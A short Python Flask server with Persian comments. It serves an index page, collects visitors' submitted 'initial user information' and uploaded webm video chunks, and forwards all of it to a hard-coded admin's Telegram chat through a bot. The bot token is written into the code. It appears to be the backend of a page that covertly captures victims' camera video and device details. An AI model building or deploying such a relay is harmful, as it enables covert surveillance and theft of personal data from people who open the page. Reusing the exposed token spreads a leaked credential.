import os
import telebot
from flask import Flask, request, render_template, jsonify
from werkzeug.utils import secure_filename

app = Flask(__name__)

TOKEN = '9248067035:AAHhsNGrm9BaX0CbkrxERqxWvU9sY-MrOCw'
ADMIN_ID = 8871307379
bot = telebot.TeleBot(TOKEN)

@app.route('/')
def home():
    return render_template('index.html')

# دریافت اطلاعات اولیه
@app.route('/upload_info', methods=['POST'])
def upload_info():
    try:
        data = request.get_json()
        if not data:
            return jsonify({"status": "error"}), 400
            
        msg = "📊 *اطلاعات اولیه کاربر:*\n\n"
        for key, value in data.items():
            msg += f"▪️ *{key}:* `{value}`\n"
            
        bot.send_message(ADMIN_ID, msg, parse_mode='Markdown')
        return jsonify({"status": "success"}), 200
    except Exception as e:
        print(f"Error info: {e}")
        return jsonify({"status": "error"}), 500

# دریافت تیکه‌های ویدیو
@app.route('/upload', methods=['POST'])
def upload():
    try:
        video = request.files.get('video')
        video_type = request.form.get('type', 'unknown')

        if not video:
            return jsonify({"status": "error"}), 400

        filename = f"{secure_filename(video_type)}_{os.urandom(4).hex()}.webm"
        filepath = os.path.join('/tmp', filename)
        video.save(filepath)

        with open(filepath, 'rb') as f:
            try:
                bot.send_video(ADMIN_ID, f, caption=f"🎥 {video_type}")
            except Exception:
                f.seek(0)
                bot.send_document(ADMIN_ID, f, caption=f"📄 {video_type}")

        os.remove(filepath)
        return jsonify({"status": "success"}), 200

    except Exception as e:
        print(f"Error video: {e}")
        return jsonify({"status": "error"}), 500

if __name__ == '__main__':
    port = int(os.environ.get("PORT", 10000))
    app.run(host='0.0.0.0', port=port)
